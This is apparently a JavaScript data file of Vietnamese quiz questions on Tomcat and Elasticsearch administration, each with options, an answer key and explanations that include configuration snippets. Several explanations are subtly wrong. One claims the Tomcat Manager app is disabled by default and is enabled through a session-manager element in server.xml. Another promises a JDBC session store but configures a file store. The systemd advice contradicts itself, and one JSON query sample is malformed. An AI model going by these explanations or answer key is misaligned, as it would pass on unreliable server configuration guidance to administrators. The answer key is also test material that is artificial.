      explain: '```xml\n<Connector port="8080" protocol="HTTP/1.1"\n           connectionTimeout="20000"\n           maxThreads="200"\n           maxConnections="8192"\n           acceptCount="100"\n           maxKeepAliveRequests="100"\n           maxParameterCount="10000"\n           compression="on"\n           URIEncoding="UTF-8"\n           redirectPort="8443" />\n```\n\n| Thuộc tính | Ý nghĩa |\n|---|---|\n| `maxThreads` | Số thread xử lý request đồng thời (worker) |\n| `maxConnections` | Số kết nối TCP tối đa; phải **> maxThreads** |\n| `acceptCount` | Hàng đợi chờ khi đã đạt `maxConnections` |\n| `connectionTimeout` | Timeout nhận request |\n| `maxKeepAliveRequests` | Số request trên 1 keep-alive connection |\n\n**Suy luận dung lượng:** mỗi thread cần ~1MB stack (mặc định `-Xss` trên 64-bit) + heap cho object. `maxThreads=200` ~ cần 1–2GB heap.\n\n**Quy tắc:** `maxThreads` ≈ (CPU cores × 5) + (tổng RAM MB / 50 KB). Nếu task I/O-bound (gọi DB), tăng lên; CPU-bound thì tăng sẽ chỉ làm nghẽn CPU.\n\nPool JDBC:\n\n```xml\n<Resource name="jdbc/myDS" auth="Container" type="javax.sql.DataSource"\n          driverClassName="org.postgresql.Driver" url="jdbc:postgresql://db:5432/app"\n          maxTotal="50" maxIdle="10" maxWaitMillis="10000"\n          validationQuery="SELECT 1" testOnBorrow="true" />\n```\n\nTổng `maxTotal` của mọi pool ≤ số connection DB cho phép!',
      refs: ['https://tomcat.apache.org/tomcat-10.1-doc/config/http.html']
    },
    {
      id: 'tomcat-04', topic: 'tomcat', level: 'advanced',
      question: 'Tomcat có bao nhiêu loại **Connector** và nên dùng loại nào?',
      options: [
        'HTTP/1.1 (NIO/NIO2), AJP (cho Apache httpd/mod_jk), và HTTP/2 (hỗ trợ TLS h2c upgrade); production thường đặt Nginx/Apache phía trước terminate TLS rồi proxy vào Tomcat qua HTTP/1.1 hoặc AJP',
        'Chỉ có HTTP/1.1',
        'HTTP/2 thay thế hoàn toàn AJP',
        'Connector định nghĩa kiểu database'
      ],
      answer: 0,
      explain: '```xml\n<!-- HTTP/1.1 voi NIO2 (mac dinh) -->\n<Connector port="8080" protocol="org.apache.coyote.http11.Http11NioProtocol"\n           maxThreads="200" URIEncoding="UTF-8" />\n\n<!-- AJP cho Apache mod_jk -->\n<Connector port="8009" protocol="AJP/1.3"\n           secretRequired="true" secret="<secret>" />\n\n<!-- HTTP/2 (TLS) -->\n<Connector port="8443" protocol="org.apache.coyote.http11.Http11NioProtocol"\n           maxThreads="200" SSLEnabled="true" >\n  <UpgradeProtocol className="org.apache.coyote.http2.Http2Protocol" />\n</Connector>\n```\n\nLưu ý bảo mật quan trọng với **AJP**: mặc định Tomcat 9.0.31+ đặt `secretRequired="true"`. Nếu để `secretRequired="false"`, attacker có thể dùng AJP để **đọc file trên server** (CVE Ghostcat) — luôn đặt secret và chỉ expose AJP trong mạng nội bộ.',
      refs: ['https://tomcat.apache.org/tomcat-10.1-doc/config/ajp.html']
    },
    {
      id: 'tomcat-05', topic: 'tomcat', level: 'basic',
      question: 'Tomcat khởi động và dừng như thế nào (ngoài `catalina.sh`)?',
      options: [
        'Dùng systemd unit (`systemctl start tomcat`) là cách chuẩn trên production; các script trong `bin/` là cách cũ',
        'Chỉ có thể chạy bằng `startup.sh`',
        'Dùng `npm start`',
        'Phải chạy trực tiếp file jar'
      ],
      answer: 0,
      explain: '```bash\n# Cach kinh dien\n$CATALINA_HOME/bin/startup.sh\n$CATALINA_HOME/bin/shutdown.sh\n$CATALINA_HOME/bin/catalina.sh run     # foreground, log ra console\n```\n\n**Systemd unit** (khuyến nghị cho production):\n\n```ini\n[Unit]\nDescription=Apache Tomcat 10.1\nAfter=network.target\n\n[Service]\nType=simple\nUser=tomcat\nGroup=tomcat\nEnvironment=CATALINA_HOME=/opt/tomcat\nEnvironment=CATALINA_BASE=/opt/tomcat/inst/app1\nEnvironment=JAVA_OPTS=\"-Xms1g -Xmx2g -XX:+UseG1GC -Djava.security.egd=file:/dev/./urandom\"\nExecStart=/opt/tomcat/bin/catalina.sh run\nExecStop=/opt/tomcat/bin/catalina.sh stop 30\nRestart=on-failure\nSuccessExitStatus=143\n\n[Install]\nWantedBy=multi-user.target\n```\n\nLuôn dùng `catalina.sh run` (foreground) để systemd theo dõi được tiến trình và restart khi chết. `startup.sh` chạy nền sẽ khiến systemd không nhận biết trạng thái.\n\nThêm `Restart=always`, `LimitNOFILE=65535`, và deploy theo cấu hình `setenv` cho biến môi trường.',
      refs: ['https://tomcat.apache.org/tomcat-10.1-doc/config/']
    },
    {
      id: 'tomcat-06', topic: 'tomcat', level: 'advanced',
      question: 'Cấu hình **session persistence** cho Tomcat cần những gì?',
      options: [
        'Session lưu trong RAM mặc định (sẽ mất khi restart hoặc khi chuyển vhost khác node); để cluster cần `PersistentManager` + JDBC store, hoặc dùng session store ngoài như Redis',
        'Chỉ cần tăng heap',
        'Bật HTTPS',
        'Thêm worker thread'
      ],
      answer: 0,
      explain: 'Mặc định Tomcat lưu session trong RAM (`StandardManager`). Vấn đề: khi deploy lại app hoặc restart, user bị logout; khi chạy nhiều instance, request có thể rơi vào node khác -> mất session.\n\n**JDBC Session Store:**\n\n```xml\n<Manager className="org.apache.catalina.session.PersistentManager"\n         persistentManagerClassName="org.apache.catalina.session.PersistentManager"\n         saveOnRestart="false">\n  <Store className="org.apache.catalina.session.FileStore" path=\"/var/lib/tomcat/sessions\" />\n</Manager>\n```\n\nHoặc dùng thư viện bên ngoài (Tomcat Redis / Hazelcast) qua `Manager` class.\n\n**Cách chuẩn trong production hiện đại:** đặt **stateless token** (JWT) hoặc session store tập trung (Redis) ở tầng ứng dụng, kết hợp **sticky session** tại load balancer nếu vẫn dùng server-side session.\n\nLưu ý: `PersistentManager` với JDBC có overhead I/O mỗi lần session thay đổi -> cần cân nhắc `saveOnRestart` và flush interval.',
      refs: ['https://tomcat.apache.org/tomcat-10.1-doc/config/manager.html']
    },
    {
      id: 'tomcat-07', topic: 'tomcat', level: 'advanced',
      question: 'Sự khác biệt giữa `WAR` (Web Application Archive) và `exploded WAR`?',
      options: [
        'WAR là file `.war` nén (zip) của ứng dụng; exploded WAR là thư mục đã giải nén cùng nội dung — Tomcat deploy cả hai, nhưng exploded cho phép sửa file không cần restart',
        'WAR là source code, exploded là binary',
        'exploded là bản nén của WAR',
        'WAR dành cho Java 8, exploded cho Java 11'
      ],
      answer: 0,
      explain: '```bash\n# Deploy file WAR\ncp app.war $CATALINA_BASE/webapps/\n\n# Deploy exploded directory\nmkdir -p $CATALINA_BASE/webapps/app\ncp -r app/* $CATALINA_BASE/webapps/app/\n\n# Undeploy\nrm -rf $CATALINA_BASE/webapps/app $CATALINA_BASE/webapps/app.war\n```\n\nĐặc điểm:\n\n- Tên thư mục / file WAR = **context path** (trừ `ROOT`): `app.war` -> `http://host:8080/app`\n- `ROOT.war` hoặc `ROOT/` -> `http://host:8080/`\n- Exploded dùng khi dev với `jrebel`/`spring-boot-devtools`, hoặc build nhanh hơn\n- **Hot deployment** (`autoDeploy=true`) bị khuyến nghị trong production vì gây rò rỉ bộ nhớ và race condition khi có nhiều thread\n- WAR có `META-INF/context.xml` để override context path',
      refs: ['https://tomcat.apache.org/tomcat-10.1-doc/config/deploy.html']
    },
    {
      id: 'tomcat-08', topic: 'tomcat', level: 'expert',
      question: 'Ứng dụng Java chạy trên Tomcat nên cấu hình **heap** như thế nào?',
      options: [
        'Đặt `-Xms` = `-Xmx` để tránh resize, tổng heap ≤ 1/4 RAM máy (nếu chỉ chạy Tomcat), dùng G1GC cho Java 11+, và đặt `MaxRAMPercentage` nếu chạy trong container',
        'Đặt `-Xmx` bằng toàn bộ RAM',
        'Không cần cấu hình heap',
        'Luôn đặt `-Xmx512m`'
      ],
      answer: 0,
      explain: '```bash\nJAVA_OPTS=\"-Xms2g -Xmx2g -XX:+UseG1GC -XX:MaxGCPauseMillis=200\"\nJAVA_OPTS=\"-XX:InitialRAMPercentage=50.0 -XX:MaxRAMPercentage=70.0\"\n```\n\nNguyên tắc:\n\n- `-Xms = -Xmx` -> tránh hiện tượng resize gây pause và tránh OS swap\n- Heap không nên vượt ~1/4 RAM (phần còn lại cho Metaspace, thread stacks, direct buffer, OS cache)\n- **Metaspace** (Java 8+): giới hạn bằng `-XX:MaxMetaspaceSize=256m` để tránh phình vô hạn do hot-reload leak\n- **Trong container**: luôn dùng `-XX:MaxRAMPercentage` để container limit thay đổi không làm JVM vượt limit (OpenJDK 10+ hỗ trợ `UseContainerSupport`)\n- G1GC là default từ Java 9, phù hợp cho heap lớn; **ZGC** (Java 11+) cho latency thấp, cần heap > 4GB\n- `JAVA_TOOL_OPTIONS`/`CATALINA_OPTS` (khác `JAVA_OPTS`) — `CATALINA_OPTS` chỉ áp dụng cho Tomcat, `JAVA_OPTS` dùng cho các tool khác',
      refs: ['https://tomcat.apache.org/tomcat-10.1-doc/config/']
    },
    {
      id: 'tomcat-09', topic: 'tomcat', level: 'expert',
      question: 'Vấn đề **memory leak** do `Static` hoặc `ThreadLocal` trong ứng dụng web Java trên Tomcat thể hiện thế nào và xử lý ra sao?',
      options: [
        'Heap tăng liên tục sau nhiều request và GC không thu hồi được (unreachable nhưng bị giữ bởi ThreadLocal/ClassLoader leak); dùng `jcmd GC.heap_dump` + MAT/VisualVM phân tích, và luôn `remove()` ThreadLocal trong `finally`',
        'Tomcat tự restart khi hết RAM',
        'Lỗi SSL certificate',
        'Session timeout quá dài'
      ],
      answer: 0,
      explain: '**Triệu chứng:** heap tăng đều theo thời gian, `Full GC` không giảm memory -> có thể là memory leak hoặc fragmentation.\n\n**Quy trình phân tích:**\n\n```bash\n# 1. Xem memory\njcmd <pid> GC.heap_info\n\n# 2. Dump heap khi vấn đề xảy ra\njcmd <pid> GC.heap_dump /tmp/heap.hprof\n\n# 3. Phan tich bang Eclipse MAT\n#    - Leak Suspects report\n#    - Dominator tree\n#    - Histogram (so sanh 2 lan dump)\n\n# 4. So sanh 2 dump de thay class/object tang dan\n```\n\n**Nguyên nhân thường gặp:**\n\n- `ThreadLocal` không `remove()` -> giữ object tới hết vòng đời thread (đặc biệt với thread pool)\n- **ClassLoader leak**: thread tạo bởi app vẫn chạy sau khi undeploy -> giữ classloader cũ -> class cũ không được GC\n- Static collection không dọn\n- Listener/connection không đóng\n\n**Xử lý:**\n\n```java\nprivate static final ThreadLocal<Ctx> CTX = new ThreadLocal<>();\ntry {\n  CTX.set(new Ctx());\n  handle();\n} finally {\n  CTX.remove();   // BAT BUOC\n}\n```\n\nVới Tomcat, cũng nên đăng ký `ServletContextListener` để dọn tài nguyên khi undeploy.',
      refs: ['https://tomcat.apache.org/tomcat-10.1-doc/config/']
    },
    {
      id: 'tomcat-10', topic: 'tomcat', level: 'advanced',
      question: 'Cấu hình **JVM tuning cho GC logging** và phân tích log GC nên làm gì?',
      options: [
        'Bật `-Xlog:gc*,safepoint:file=/var/log/tomcat/gc.log:time,uptime,level,tags:filecount=10,filesize=20M` và dùng GCEasy / GCViewer để đọc; ghi log ra file riêng chứ không để trong stdout của ứng dụng',
        'Chỉ cần `-verbose:gc`',
        'Không cần log GC',
        'Ghi log GC vào cùng file catalina.out'
      ],
      answer: 0,
      explain: '```bash\nJAVA_OPTS=\"-Xms2g -Xmx2g -XX:+UseG1GC \\\n  -Xlog:gc*,gc+heap=debug,safepoint:file=/var/log/tomcat/gc.log:time,uptime,level,tags:filecount=10,filesize=20M \\\n  -XX:+HeapDumpOnOutOfMemoryError -XX:HeapDumpPath=/var/log/tomcat/\"\n```\n\nCác chỉ số cần theo dõi:\n\n- **Tần suất & thời gian GC**: GC quá thường xuyên -> heap quá nhỏ; quá lâu -> pause ảnh hưởng latency\n- **Promotion failed / to-space exhausted**: heap quá nhỏ hoặc survivor space quá nhỏ\n- **Humongous allocation** (G1): đối tượng > 0.5 region -> tăng `-XX:G1HeapRegionSize`\n- **Số lần GC mỗi giờ** tăng dần -> rò rỉ bộ nhớ\n\nCông cụ: **GCEasy** (https://gceasy.io), GCViewer, Mission Control.\n\nLưu ý: file log cần **rotate** và **giới hạn disk**, tránh đầy ổ trong production.',
      refs: ['https://docs.oracle.com/en/java/javase/21/gctuning/']
    },
    {
      id: 'tomcat-11', topic: 'tomcat', level: 'expert',
      question: 'Tomcat có thể đứng sau **reverse proxy**. Cần cấu hình gì để app nhận đúng scheme, host và IP client?',
      options: [
        'Proxy phải set `X-Forwarded-For` và `X-Forwarded-Proto`/`X-Forwarded-Host`; Tomcat set `RemoteIpValve` trong server.xml để ghi đè `remoteAddr`, `scheme`, `serverPort` với giá trị từ header',
        'Không cần cấu hình gì, Tomcat tự xử lý',
        'Chỉ cần bật HTTPS trong Tomcat',
        'Set `useBodyTagForForward`'
      ],
      answer: 0,
      explain: '```xml\n<Valve className=\"org.apache.catalina.valves.RemoteIpValve\"\n       remoteIpHeader=\"x-forwarded-for\"\n       protocolHeader=\"x-forwarded-proto\"\n       protocolHeaderHttpsValue=\"https\"\n       hostHeader=\"x-forwarded-host\"\n       internalProxies=\"10\\\\.\\\\d{1,3}\\\\.\\\\d{1,3}\\\\.\\\\d{1,3}|192\\\\.168\\\\.\\\\d{1,3}\\\\.\\\\d{1,3}\" />\n```\n\n**Vì sao cần**: mặc định Tomcat nhìn socket TCP nên `remoteAddr` là IP của proxy, `scheme` là `http`, `secure=false` -> app tạo link sai, redirect sai, và filter IP thực hiện sai.\n\n**Rủi ro bảo mật:** `RemoteIpValve` phải chỉ trust header từ proxy **đã xác thực** (dùng `internalProxies`). Nếu để mở rộng, attacker gửi `X-Forwarded-For` giả -> giả mạo IP client, bypass IP-based filter/WAF.\n\nNgoài ra Spring Boot cần cấu hình:\n\n```properties\nserver.forward-headers-strategy=framework\n```',
      refs: ['https://tomcat.apache.org/tomcat-10.1-doc/config/filter.html']
    },
    {
      id: 'tomcat-12', topic: 'tomcat', level: 'advanced',
      question: 'So sánh **Tomcat** với **Undertow** và **Jetty**?',
      options: [
        'Tomcat: đầy đủ Servlet/JSP, chuẩn Jakarta EE; Jetty: nhẹ, nhúng tốt trong Spring Boot, hỗ trợ WebSocket mạnh; Undertow: nhẹ, hiệu năng cao cho request/response đơn giản, do Red Hat bảo trì',
        'Cả ba giống hệt nhau',
        'Tomcat chỉ hỗ trợ HTTP/1.0',
        'Undertow và Jetty là hai tên gọi khác của Tomcat'
      ],
      answer: 0,
      explain: '| | Tomcat | Jetty | Undertow |\n|---|---|---|---|\n| Nhà phát triển | Apache | Eclipse | Red Hat / WildFly |\n| Trọng tâm | Tính đầy đủ, chuẩn | Nhẹ, linh hoạt | Nhẹ, hiệu năng cao |\n| Spring Boot default | Có (mặc định) | Không | Không |\n| WebSocket | Tốt | Rất tốt | Tốt |\n| HTTP/2 | Có | Có | Có |\n| Phù hợp | Legacy, cần đầy đủ chuẩn | Cloud-native, nhúng | High-throughput, Red Hat stack |\n\n```xml\n<!-- Spring Boot: doi sang Jetty -->\n<dependency>\n  <groupId>org.springframework.boot</groupId>\n  <artifactId>spring-boot-starter-jetty</artifactId>\n</dependency>\n```\n\nLưu ý: Jetty 12 đã tách cấu trúc (core/server) khác Jetty 10/11; Undertow cần `spring-boot-starter-undertow` và loại bỏ tomcat starter.',
      refs: ['https://tomcat.apache.org/']
    },
    {
      id: 'tomcat-14', topic: 'tomcat', level: 'expert',
      question: 'Vì sao **Tomcat Manager / Host Manager** phải bị vô hiệu hoá trong production?',
      options: [
        'Chúng cho phép upload/deploy WAR và quản lý app từ xa; nếu bị truy cập trái phép -> attacker có thể deploy mã độc, mất toàn quyền trên server',
        'Chúng làm chậm Tomcat',
        'Chúng không tương thích với Java 11',
        'Chúng chỉ hoạt động ở chế độ debug'
      ],
      answer: 0,
      explain: '**Mặc định Tomcat KHÔNG bật Manager app** — bạn phải khai báo thủ công trong `conf/server.xml`:\n\n```xml\n<Host name=\"localhost\" appBase=\"webapps\" unpackWARs=\"true\" autoDeploy=\"true\">\n  <Manager pathname=\"/manager\" />\n</Host>\n```\n\nRủi ro nếu bật và không bảo vệ:\n\n- `/manager/html` cho phép upload WAR -> **RCE**\n- Không giới hạn IP, dùng user/pass trong `tomcat-users.xml`\n- Nhiều trường hợp lộ tomcat manager vì đặt user/pass yếu\n\n**Khuyến nghị:**\n\n1. **Xoá hẳn** `webapps/manager` và `webapps/host-manager` khỏi image\n2. Nếu cần dùng -> giới hạn IP qua `RemoteAddrValve` và cấu hình HTTPS + RBAC mạnh\n3. Bật `unpackWARs`/`autoDeploy=false` trong production (hiệu năng + an toàn)\n4. Không expose port Tomcat trực tiếp ra Internet; chỉ qua reverse proxy có auth\n\n```dockerfile\nRUN rm -rf $CATALINA_HOME/webapps/manager $CATALINA_HOME/webapps/host-manager\n```',
      refs: ['https://tomcat.apache.org/tomcat-10.1-doc/manager-howto.html']
    },

    /* ======================= ELASTICSEARCH ======================= */
    {
      id: 'es-01', topic: 'elasticsearch', level: 'basic',
      question: 'Elasticsearch là gì?',
      options: [
        'Search và analytics engine phân tán, dựa trên Apache Lucene, lưu trữ dữ liệu dạng JSON theo mô hình document/index',
        'Cơ sở dữ liệu quan hệ (RDBMS) chuẩn SQL',
        'Message broker đơn giản cho queue',
        'Data lake lưu trữ file phẳng'
      ],
      answer: 0,
      explain: '**Elasticsearch** là distributed search & analytics engine, xây trên **Lucene** (search library Java hiệu năng cao).\n\nKhái niệm cốt lõi:\n\n- **Document**: đơn vị JSON\n- **Index**: collection các document, giống bảng nhưng schema-free\n- **Shard**: phân mảnh của index, là đơn vị lưu trữ thực tế (Lucene index)\n- **Replica**: bản sao của shard để HA\n- **Mapping**: định nghĩa field và kiểu dữ liệu (dynamic mapping mặc định)\n- **Analyzer**: bộ tách token & chuẩn hoá text\n\nHệ sinh thái: **Elastic Stack (ELK/Elastic)** = Elasticsearch + Kibana (visualize) + Logstash/Beats (ingest) + Elastic Agent.\n\nỨng dụng phổ biến: full-text search, log analytics (ELK), APM, SIEM, search trong ứng dụng (product search, autocomplete).',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/index.html']
    },
    {
      id: 'es-02', topic: 'elasticsearch', level: 'basic',
      question: 'Cấu trúc một JSON document trong Elasticsearch trông như thế nào?',
      options: [
        'Một object JSON với các field, có `_id` (auto-gen hoặc do bạn cung cấp) và `_source` chứa dữ liệu gốc',
        'Một mảng JSON phải có cùng kiểu dữ liệu',
        'Một bảng SQL được chuyển đổi',
        'Một file CSV nén'
      ],
      answer: 0,
      explain: '```json\nPUT /products/_doc/1?refresh=true\n{\n  "name": "Mechanical Keyboard",\n  "brand": "Keychron",\n  "price": 89.99,\n  "tags": ["keyboard", "mechanical"],\n  "in_stock": true,\n  "created_at": "2026-01-15T10:30:00Z",\n  "specs": { "switches": "brown", "layout": "75%" },\n  "reviews": [ { "user": "a", "rating": 5 } ]\n}\n```\n\nTrả về:\n\n```json\n{\n  "_index": "products",\n  "_id": "1",\n  "_version": 1,\n  "result": "created",\n  "_shards": { "total": 2, "successful": 1, "failed": 0 },\n  "_seq_no": 0,\n  "_primary_term": 1\n}\n```\n\nĐặc điểm: **schema-less** (mỗi document có thể có field khác nhau), nhưng **mapping** sẽ tự suy luận kiểu khi index lần đầu -> cần cẩn thận vì kiểu đã tạo không đổi được.',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/docs-index.html']
    },
    {
      id: 'es-03', topic: 'elasticsearch', level: 'advanced',
      question: 'Vì sao **mapping** quan trọng trong Elasticsearch?',
      options: [
        'Mapping định nghĩa kiểu dữ liệu và cách phân tích của từng field, quyết định index/tokenize; sai mapping có thể gây lỗi "mapper_parsing_exception" và không sửa được sau khi đã index',
        'Mapping quy định phân quyền truy cập',
        'Mapping là backup của dữ liệu',
        'Mapping không quan trọng vì Elasticsearch tự xử lý'
      ],
      answer: 0,
      explain: '```json\nPUT /products\n{\n  "mappings": {\n    "properties": {\n      "name":     { "type": "text", "analyzer": "standard", "fields": { "keyword": { "type": "keyword" } } },\n      "brand":    { "type": "keyword" },\n      "price":    { "type": "scaled_float", "scaling_factor": 100 },\n      "tags":     { "type": "keyword" },\n      "in_stock": { "type": "boolean" },\n      "created_at": { "type": "date\" },\n      "description": { "type": "text" }\n    }\n  }\n}\n```\n\nVấn đề của **dynamic mapping**: lần index đầu, ES đoán kiểu từ giá trị đầu tiên.\n\n```json\n{ "mappings": { "dynamic": "strict" } }   // tu cho phep -> bao loi ngay\n```\n\nHệ quả: field từng là string `"123"` rồi sau đó là số `123` -> **conflict** vì kiểu đã khóa.\n\nGiải pháp: **index template** + **ILM** để chuẩn hoá mapping cho mọi index mới, và chuẩn hoá dữ liệu trước khi index (ví dụ dùng Ingest pipeline để ép kiểu).',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/mapping.html']
    },
    {
      id: 'es-04', topic: 'elasticsearch', level: 'advanced',
      question: 'Khác biệt giữa `text` và `keyword` trong mapping?',
      options: [
        '`text` được phân tích thành token và lưu trong inverted index (tìm kiếm toàn văn); `keyword` lưu nguyên văn, không phân tích (dùng cho exact match, sort, aggregate)',
        '`text` nhỏ hơn `keyword`',
        '`keyword` chỉ dùng cho số',
        'Không khác biệt'
      ],
      answer: 0,
      explain: 'Ví dụ giá trị `"Quick Brown Fox"`:\n\n- `text` (standard analyzer) -> tokens: `quick`, `brown`, `fox` -> tìm "brown" ra kết quả\n- `keyword` -> lưu nguyên chuỗi `Quick Brown Fox` -> chỉ match chính xác\n\n**Mẹo quan trọng:** field `text` nên luôn có sub-field `keyword`:\n\n```json\n"mappings": {\n  "properties": {\n    "name": {\n      "type": "text",\n      "fields": { "raw": { "type": "keyword" } }\n    }\n  }\n}\n```\n\nKhi đó:\n\n```json\n{ "query": { "match": { "name": "keyboard" } },        // full-text\n{ "query": { "term": { "name.raw": "Keychron K2" } }, // exact\n{ "aggs": { "by_brand": { "terms": { "field": "brand" } } } } }  // bucket theo keyword\n```\n\n**Vì sao?** `text` không thể dùng cho `terms` aggregation hoặc sort (không "doc values") -> sẽ báo lỗi `Fielddata is disabled on text fields by default`.',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/keyword.html']
    },
    {
      id: 'es-05', topic: 'elasticsearch', level: 'advanced',
      question: 'Shard và Replica trong Elasticsearch hoạt động thế nào?',
      options: [
        'Mỗi index được chia thành N primary shard và N replica shard; primary và replica không cùng nằm trên một node để đảm bảo HA; khi node chết, replica được promote lên thành primary',
        'Shard là bản sao lưu trên 3 node, replica là backup ngoài cluster',
        'Shard và replica là hai tên gọi cho cùng một thứ',
        'Replica tự động tăng số shard'
      ],
      answer: 0,
      explain: '```json\nPUT /products\n{\n  "settings": {\n    "number_of_shards": 3,\n    "number_of_replicas": 1,\n    "refresh_interval": "1s"\n  }\n}\n```\n\n- **Primary shard**: chủ sở hữu, thực hiện ghi, có `index` operation\n- **Replica shard**: bản sao, phục vụ đọc và dự phòng\n- Với `number_of_shards=3, replicas=1` -> cần **tối thiểu 2 node** để phân bổ primary/replica lên node khác nhau\n- **Không thể thay đổi số primary shard** sau khi tạo index (trừ khi reindex hoặc split/shrink)\n- Quy tắc sizing: shard nên chứa **10–50 GB** (một số hướng dẫn: 20–40GB), và **một node nên chứa ≤ 20 shard** (tùy heap)\n\n```bash\nGET /_cluster/health?pretty\nGET /_cat/shards/products?v\nGET /_cat/nodes?v\n```\n\nĐịnh nghĩa lại số replica có thể làm động (`number_of_replicas`) — thường đặt 1 trong prod, tăng lên 2 nếu cần HA mạnh hơn.',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/scalability.html']
    },
    {
      id: 'es-06', topic: 'elasticsearch', level: 'advanced',
      question: 'Cấu hình **shard allocation awareness** và `cluster.routing.allocation.awareness.attributes` dùng để làm gì?',
      options: [
        'Phân bổ shard/replica giữa các failure domain (rack, zone, data center) để tránh mất toàn bộ shard khi một rack/zone hỏng',
        'Tăng tốc độ query',
        'Giảm số shard',
        'Bật chế độ chỉ đọc'
      ],
      answer: 0,
      explain: '```yaml\ncluster.routing.allocation.awareness.attributes: rack_id\n```\n\n```json\nPUT /_cluster/settings\n{ "persistent": { "cluster.routing.allocation.awareness.attributes": "zone,rack_id" } }\n```\n\nGán thuộc tính cho node:\n\n```yaml\nnode.attr.rack_id: rack-1\nnode.attr.zone: zone-a\n```\n\nKết quả: ES **không** đặt primary và replica của cùng shard trong cùng rack/zone -> khi rack A chết, dữ liệu vẫn còn.\n\nKèm theo cần **anti-affinity** cho container (Kubernetes) để node ES không bị dồn vào cùng host:\n\n```yaml\npodAntiAffinity:\n  requiredDuringSchedulingIgnoredDuringExecution:\n    - labelSelector:\n        matchExpressions:\n          - key: app\n            operator: In\n            values: [elasticsearch]\n      topologyKey: kubernetes.io/hostname\n```\n\nCũng nên bật `cluster.routing.allocation.disk.watermark` để tránh đẩy shard vào node gần đầy disk.',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/allocation-awareness.html']
    },
    {
      id: 'es-07', topic: 'elasticsearch', level: 'expert',
      question: 'Điều gì xảy ra khi một node trong Elasticsearch gặp sự cố (node down)?',
      options: [
        'Cluster chuyển shard không có primary sang trạng thái UNASSIGNED; nếu có replica thì promote replica lên làm primary trong vài giây; nếu không có replica, shard mất dữ liệu cho đến khi node hồi phục',
        'Toàn bộ cluster dừng hoạt động ngay',
        'Dữ liệu bị xoá ngay lập tức',
        'Cluster tự tăng số shard'
      ],
      answer: 0,
      explain: '**Trạng thái cluster:** GREEN (mọi primary+replica assigned) → YELLOW (primary đủ, replica thiếu) → RED (có primary chưa assigned, dữ liệu không đầy đủ).\n\n```bash\n# Theo doi trang thai\nGET /_cluster/health?pretty\nGET /_cluster/health?level=indices\n\n# Xem shard bi unassigned\nGET /_cat/shards?v\nGET /_cluster/allocation/explain\n```\n\n**Quy trình xử lý:**\n\n1. Kiểm tra node có lên lại không (OOM? disk đầy? lỗi mạng?)\n2. Nếu node vĩnh viễn mất: `POST /_cluster/reroute` với `allocate_stale_primary` hoặc dùng tool phục hồi snapshot\n3. Giá trị `unassigned.shards` và `cluster.routing.allocation.awareness` ảnh hưởng tới khả năng phân bổ lại\n\n**Phòng tránh:**\n\n- Luôn có ít nhất 1 replica (2 replica cho HA mạnh hơn)\n- Giám sát `disk.used`, heap, GC\n- Dùng **snapshot** định kỳ (S3/repository) để phục hồi dữ liệu\n\n```bash\nPUT /_snapshot/my_repo/daily\n{ "type": "fs", "settings": { "location": "/mnt/backups" } }\nPUT /_snapshot/my_repo/daily/snap-20260101\n{ "indices": "products-*" }\n```',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/high-availability.html']
    },
    {
      id: 'es-08', topic: 'elasticsearch', level: 'expert',
      question: 'Vì sao nên dùng **ILM (Index Lifecycle Management)**?',
      options: [
        'Tự động quản lý vòng đời index theo policy (rollover, shrink, delete) — hạn chế số shard, tối ưu query theo tuổi dữ liệu và tiết kiệm storage',
        'Tăng tốc độ index',
        'Backup dữ liệu tự động',
        'Thay thế hoàn toàn snapshot'
      ],
      answer: 0,
      explain: '```json\nPUT /_ilm/policy/logs_policy\n{\n  "policy": {\n    "phases": {\n      "hot": {\n        "actions": {\n          "set_priority": { "priority": 100 },\n          "rollover\": { "max_primary_shard_size": "50gb", "max_age": \"1d\" }\n        }\n      },\n      "warm": {\n        "min_age": \"2d\",\n        "actions": {\n          "shrink": { "number_of_shards": 1 },\n          "forcemerge": { "max_num_segments": 1 },\n          "set_priority": { "priority": 50 }\n        }\n      },\n      "cold": { "min_age": \"7d", "actions": { "set_priority": { "priority": 0 } } },\n      "delete": { "min_age": "30d", "actions": { "delete": {} } }\n    }\n  }\n}\n```\n\nKết hợp với **Data Stream** (index template có `data_stream`) cho log/timeseries:\n\n```json\nPUT /_index_template/logs-template\n{\n  "index_patterns": ["logs-*"],\n  "data_stream": {},\n  "template": {\n    "settings": { "number_of_shards": 1, "number_of_replicas": 1 },\n    "mappings": { "properties": { "@timestamp": { "type": "date" } } }\n  },\n  "priority": 200\n}\n```\n\n**Lợi ích:** rollover tự động (log nhiều -> shard nhỏ, index nhiều -> query nhanh hơn do chỉ query vài index thay vì toàn bộ), shrink giảm overhead shard, delete giải phóng storage.\n\nLưu ý: ILM không backup dữ liệu — vẫn cần snapshot.',
      refs: ['https://www.elastic.co/guide/en/elasticsearch/reference/current/index-lifecycle-management.html']
    },
    {
      id: 'es-09', topic: 'elasticsearch', level: 'expert',
      question: '`refresh_interval` ảnh hưởng thế nào đến hiệu năng và tính nhận thức "near real-time"?',
      options: [
        'Index chỉ search được sau khi segment refresh (mặc định 1s) -> dữ liệu mới không thấy ngay; đặt lớn hơn (30s-5m) để giảm I/O, và dùng `?refresh=wait_for` hoặc `?refresh=true` khi cần đọc ngay',
        'Không ảnh hưởng gì',
        'Chỉ ảnh hưởng đến việc xoá index',
        'Ảnh hưởng đến số shard'
      ],
      answer: 0,
